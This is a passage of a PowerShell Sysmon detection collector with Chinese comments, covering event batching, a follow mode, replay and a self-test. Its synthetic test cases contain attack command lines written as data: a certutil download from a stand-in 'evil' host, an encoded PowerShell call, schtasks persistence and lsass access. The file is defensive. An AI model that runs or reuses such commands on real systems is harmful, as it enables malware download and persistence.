# 1,3,11,13,22，导致依赖 8/10/25 的 R17–R19 在生产计划任务（-Once）下永远不可达；
# R7 依赖的 ImageLoad(7) 两条路径都没订阅。这里把 ID 收敛成常量 + 单一拉取入口，
# 任何路径都不得再各自写死列表（回归测试见 tests/Sysmon-Collector.Tests.ps1）。
#: 核心事件：进程创建 / 网络连接 / 文件落盘 / 注册表写入 / DNS 查询（R1–R6、R8–R16 依赖）
$script:CoreEventIds = @(1, 3, 11, 13, 22)
#: 注入类事件：CreateRemoteThread(8) / ProcessAccess(10) / ProcessTampering(25)（R17–R19 依赖）
$script:InjectionEventIds = @(8, 10, 25)
#: ImageLoad(7)：R7 依赖，事件量极大，默认不采集
$script:ImageLoadEventId = 7

function Get-AegisEventBatch {
    <#
      -Once / -Follow 共用的唯一采集入口。
      核心事件与注入类事件**分批拉取、各自限额**：混检时高频 ProcessAccess(10) 会把
      1/3/11/13 挤出 MaxEvents 窗口，等于用「补 R17–R19」换来「丢 R1–R16」。
      -Since 指定时间窗（-Once）；-AfterRecordId 指定增量水位（-Follow），两者可同用。
    #>
    param(
        [datetime]$Since,
        [int]$MaxEvents = 2000,
        [int]$InjectionMaxEvents = 500,
        [switch]$IncludeImageLoad,
        [long]$AfterRecordId = 0,
        [int]$IncrementalMaxEvents = 200
    )
    $queries = @(
        @{ Ids = $script:CoreEventIds;      Cap = $(if ($Since) { $MaxEvents } else { $IncrementalMaxEvents }) },
        @{ Ids = $(if ($IncludeImageLoad) { @($script:InjectionEventIds) + $script:ImageLoadEventId } else { $script:InjectionEventIds })
           Cap = $(if ($Since) { $InjectionMaxEvents } else { $IncrementalMaxEvents }) }
    )
    $collected = New-Object System.Collections.ArrayList
    foreach ($q in $queries) {
        $filter = @{ LogName = $script:Channel; Id = @($q.Ids) }
        if ($Since) { $filter['StartTime'] = $Since }
        try {
            foreach ($rec in @(Get-WinEvent -FilterHashtable $filter -MaxEvents $q.Cap -ErrorAction Stop)) {
                if ($AfterRecordId -gt 0 -and $rec.RecordId -le $AfterRecordId) { continue }
                [void]$collected.Add($rec)
            }
        } catch {
            # 该批次窗口内无事件时 Get-WinEvent 会抛错，属正常情况，不得影响另一批次
            Write-Verbose ('拉取事件为空或失败（Id=' + ($q.Ids -join ',') + '）：' + $_.Exception.Message)
        }
    }
    # 两批 ID 不重叠，去重只是兜底（防止后续调整 ID 集合时出现重复处理）
    return @($collected | Sort-Object RecordId -Unique)
}

# ---------------------------------------------------------------- 主流程
function Invoke-Once {
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $immune = Get-ImmuneTolerance
    $since = (Get-Date).AddMinutes(-1 * $Minutes)

    if (-not (Get-WinEvent -ListLog $script:Channel -ErrorAction SilentlyContinue)) {
        Write-Warning "Sysmon 未安装或通道不存在：$($script:Channel)"
        Write-Warning "安装步骤：运行根目录 Install-Aegis.ps1（自动下载 Sysmon、校验签名并注册），或手动执行："
        Write-Warning "  1) 下载 https://download.sysinternals.com/files/Sysmon.zip 并解压"
        Write-Warning "  2) sysmon64.exe -accepteula -i tools\sysmon\aegis-sysmon.xml"
        Write-Warning "注意：winget 没有 Microsoft.Sysmon 包，不要用 winget 安装。"
        return
    }

    # 核心事件与注入类事件分批拉取、各自限额（见 Get-AegisEventBatch 注释）
    $records = @(Get-AegisEventBatch -Since $since -MaxEvents $MaxEvents `
            -InjectionMaxEvents $InjectionMaxEvents -IncludeImageLoad:$IncludeImageLoad)
    if ($records.Count -eq 0) {
        Write-Verbose "窗口内没有可处理的事件（可能是 Sysmon 未开启对应事件类型）"
    }

    foreach ($rec in $records) {
        $script:Stats.collected++
        $ev = ConvertFrom-SysmonEvent -Record $rec
        # 只对进程创建/网络/模块加载做行为判定；文件与注册表事件用于 R5/R7
        $hits = Invoke-RuleEngine -Event $ev -Immune $immune
        foreach ($hit in $hits) { $script:Stats.matched++; Write-Alert -Alert $hit }
    }
    $sw.Stop()
    $script:Stats.elapsedMs = $sw.ElapsedMilliseconds
    Show-Stats
}

function Invoke-Follow {
    <#
      增量订阅：以 Event Log（事件源）为输入，按 RecordId 增量拉取。
      注意：Register-ObjectEvent 的 -Action 运行在独立 runspace，无法调用本脚本函数，
      因此这里用"事件日志增量拉取"替代 watcher（仍是事件驱动数据源，不再是 WMI 进程轮询）。
    #>
    param([int]$IntervalSeconds = 2)

    $immune = Get-ImmuneTolerance
    $lastRecordId = 0
    try {
        $lastRecordId = (Get-WinEvent -LogName $script:Channel -MaxEvents 1 -ErrorAction Stop).RecordId
    } catch {
        Write-Warning "Sysmon 未安装或通道不存在：$($script:Channel)"
        return
    }

    Write-Host "事件驱动模式启动（增量订阅 $($script:Channel)，间隔 ${IntervalSeconds}s，Ctrl+C 退出）" -ForegroundColor Cyan
    Write-Host "免疫耐受：进程名 $($immune.processNames.Count) / 路径 $($immune.paths.Count) / 命令行模式 $($immune.cmdlinePatterns.Count)" -ForegroundColor DarkGray

    $poll = 0
    try {
        while ($true) {
            $poll++
            if ($poll % 30 -eq 0) { $immune = Get-ImmuneTolerance }   # 每 ~60s 刷新白名单
            # 与 -Once 共用同一事件 ID 来源与分批限额，避免两条路径再次漂移
            $recs = @(Get-AegisEventBatch -AfterRecordId $lastRecordId `
                    -IncludeImageLoad:$IncludeImageLoad)
            foreach ($rec in $recs) {
                $lastRecordId = [Math]::Max($lastRecordId, $rec.RecordId)
                $script:Stats.collected++
                $ev = ConvertFrom-SysmonEvent -Record $rec
                foreach ($hit in (Invoke-RuleEngine -Event $ev -Immune $immune)) {
                    $script:Stats.matched++
                    Write-Alert -Alert $hit
                }
            }
            Start-Sleep -Seconds $IntervalSeconds
        }
    } finally {
        $script:Stats.elapsedMs = 0
        Show-Stats
        Write-Host "已停止订阅。" -ForegroundColor DarkGray
    }
}

function Show-Stats {
    Write-Host ("统计：采集 {0} 条事件 / 命中 {1} 条告警 / 白名单压制 {2} 条 / 速率抑制 {3} 条 / 耗时 {4} ms" -f `
            $script:Stats.collected, $script:Stats.matched, $script:Stats.suppressed, $script:Stats.rateLimited, $script:Stats.elapsedMs) -ForegroundColor Cyan
}

function Invoke-SelfTest {
    <# 用合成事件验证规则逻辑，无需安装 Sysmon。 #>
    $immune = [pscustomobject]@{
        processNames = @('Code', 'devenv')
        paths = @('C:\Program Files\Microsoft VS Code\')
        cmdlinePatterns = @()
    }
    $cases = @(
        @{ name = 'Word 派生 PowerShell（应命中 R1）'; expect = 'R1'; ev = [pscustomobject]@{ TimeCreated = Get-Date; ParentImage = 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE'; Image = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; CommandLine = 'powershell.exe' } },
        @{ name = '编码命令行（应命中 R2）'; expect = 'R2'; ev = [pscustomobject]@{ TimeCreated = Get-Date; Image = 'C:\Windows\System32\cmd.exe'; CommandLine = 'powershell -enc SQBFAFgA' } },
        @{ name = '下载执行（应命中 R3）'; expect = 'R3'; ev = [pscustomobject]@{ TimeCreated = Get-Date; Image = 'C:\Windows\System32\cmd.exe'; CommandLine = 'certutil -urlcache -split -f http://evil/x.exe x.exe' } },
        @{ name = '持久化注册（应命中 R4）'; expect = 'R4'; ev = [pscustomobject]@{ TimeCreated = Get-Date; Image = 'C:\Windows\System32\schtasks.exe'; CommandLine = 'schtasks /create /tn evil /tr c:\x.exe /sc onlogon' } },
        @{ name = 'Startup 目录落盘 exe（应命中 R5）'; expect = 'R5'; ev = [pscustomobject]@{ TimeCreated = Get-Date; TargetFilename = 'C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.exe' } },
        @{ name = '开发机 Temp 落盘（应被上下文白名单放行）'; expect = ''; ev = [pscustomobject]@{ TimeCreated = Get-Date; TargetFilename = 'D:\Temp\build\a.exe' } },
        @{ name = '非常规端口外联（应命中 R6）'; expect = 'R6'; ev = [pscustomobject]@{ TimeCreated = Get-Date; Image = 'C:\Users\u\a.exe'; DestinationIp = '1.2.3.4'; DestinationPort = '4444' } },
        @{ name = '白名单压制（不应命中）'; expect = ''; ev = [pscustomobject]@{ TimeCreated = Get-Date; Image = 'C:\Program Files\Microsoft VS Code\Code.exe'; CommandLine = 'Code.exe --disable-gpu' } },
        @{ name = '正常办公行为（不应命中）'; expect = ''; ev = [pscustomobject]@{ TimeCreated = Get-Date; Image = 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE'; ParentImage = 'C:\Windows\explorer.exe'; CommandLine = 'WINWORD.EXE /n' } },
        @{ name = '注册表 Run 键写入（应命中 R16）'; expect = 'R16'; ev = [pscustomobject]@{ TimeCreated = Get-Date; TargetObject = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater' } },
        @{ name = 'Winlogon Shell 篡改（应命中 R16）'; expect = 'R16'; ev = [pscustomobject]@{ TimeCreated = Get-Date; TargetObject = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell' } },
        @{ name = '普通注册表写入（不应命中）'; expect = ''; ev = [pscustomobject]@{ TimeCreated = Get-Date; TargetObject = 'HKLM\SOFTWARE\Contoso\Settings\Theme' } }
        @{ name = '远程线程注入到 lsass（应命中 R17）'; expect = 'R17'; ev = [pscustomobject]@{ TimeCreated = Get-Date; SourceImage = 'C:\Users\u\AppData\Local\Temp\x.exe'; TargetImage = 'C:\Windows\System32\lsass.exe' } },
        @{ name = '可疑进程读取 lsass（应命中 R18）'; expect = 'R18'; ev = [pscustomobject]@{ TimeCreated = Get-Date; SourceImage = 'C:\Users\u\a.exe'; TargetImage = 'C:\Windows\System32\lsass.exe'; GrantedAccess = '0x1410' } },
        @{ name = '进程映像被替换（应命中 R19）'; expect = 'R19'; ev = [pscustomobject]@{ TimeCreated = Get-Date; Image = 'C:\Windows\explorer.exe'; TamperType = 'Image is replaced' } },
        @{ name = '系统组件访问 lsass（不应命中）'; expect = ''; ev = [pscustomobject]@{ TimeCreated = Get-Date; SourceImage = 'C:\Windows\System32\svchost.exe'; TargetImage = 'C:\Windows\System32\lsass.exe'; GrantedAccess = '0x1410' } }
    )

    $pass = 0; $fail = 0
    foreach ($c in $cases) {
        $hits = Invoke-RuleEngine -Event $c.ev -Immune $immune
        $ids = @($hits | ForEach-Object { $_.rule })
        $ok = if ($c.expect) { $ids -contains $c.expect } else { $ids.Count -eq 0 }
        if ($ok) { $pass++; Write-Host ("  PASS  {0}" -f $c.name) -ForegroundColor Green }
        else { $fail++; Write-Host ("  FAIL  {0}  期望={1} 实际={2}" -f $c.name, $c.expect, ($ids -join ',')) -ForegroundColor Red }
    }
    Write-Host ("自测结果：$pass 通过 / $fail 失败（共 $($cases.Count) 项）") -ForegroundColor $(if ($fail -eq 0) { 'Green' } else { 'Red' })
    return ($fail -eq 0)
}

# ---------------------------------------------------------------- 入口
if ($LoadOnly) { return }

# ---------------------------------------------------------------- 只读回放（双跑对比用）
if ($ReplayXml) {
    if (-not (Test-Path -LiteralPath $ReplayXml)) {
        Write-Output ('{"error":"xml not found","path":"' + $ReplayXml + '"}')
        exit 1
    }
    $doc = New-Object System.Xml.XmlDocument
    $doc.Load($ReplayXml)
    $counts = @{}
    $matches = @()
    $eventCount = 0
    foreach ($evNode in @($doc.SelectNodes('//*[local-name()="Event"]'))) {
        $eventCount++
        $data = @{}
        foreach ($d in $evNode.SelectNodes('.//*[local-name()="EventData"]/*[local-name()="Data"]')) {
            $name = [string]$d.GetAttribute('Name')
            if (-not $name) { $name = [string]$d.Name }
            $data[$name] = [string]$d.InnerText
        }
        $idNode = $evNode.SelectSingleNode('.//*[local-name()="System"]/*[local-name()="EventID"]')
        if (-not $idNode) { continue }
        $eventId = [int]$idNode.InnerText
        $tNode = $evNode.SelectSingleNode('.//*[local-name()="System"]/*[local-name()="TimeCreated"]')
        $timeText = if ($tNode) { $tNode.GetAttribute('SystemTime') } else { '' }
        $time = if ($timeText) { [datetime]::Parse($timeText, [System.Globalization.CultureInfo]::InvariantCulture, [System.Globalization.DateTimeStyles]::RoundtripKind) } else { Get-Date }
        try {
            $norm = ConvertFrom-SysmonEventData -Data $data -TimeCreated $time -EventId $eventId
            # 回放刻意传 $null 作为免疫耐受：只比"纯规则命中"，与 Python core 口径一致
            foreach ($hit in @(Invoke-RuleEngine -Event $norm -Immune $null)) {
                $rid = [string]$hit.rule
                if ($counts.ContainsKey($rid)) { $counts[$rid] = [int]$counts[$rid] + 1 } else { $counts[$rid] = 1 }
                if ($matches.Count -lt 500) {
                    $matches += [pscustomobject]@{
                        rule = $rid
                        ts   = [string]$norm.TimeCreated
                        image = [string]$norm.Image
                        cmd   = [string]$norm.CommandLine
                        target = [string]$norm.TargetObject
                    }
                }
            }
        } catch { }
    }
    $result = [pscustomobject]@{ events = $eventCount; by_rule = $counts; matches = $matches }
    Write-Output ($result | ConvertTo-Json -Compress -Depth 4)
    exit 0
}

if ($SelfTest) {
    $ok = Invoke-SelfTest
    exit $(if ($ok) { 0 } else { 1 })
}
elseif ($Follow) { Invoke-Follow }
else { Invoke-Once }
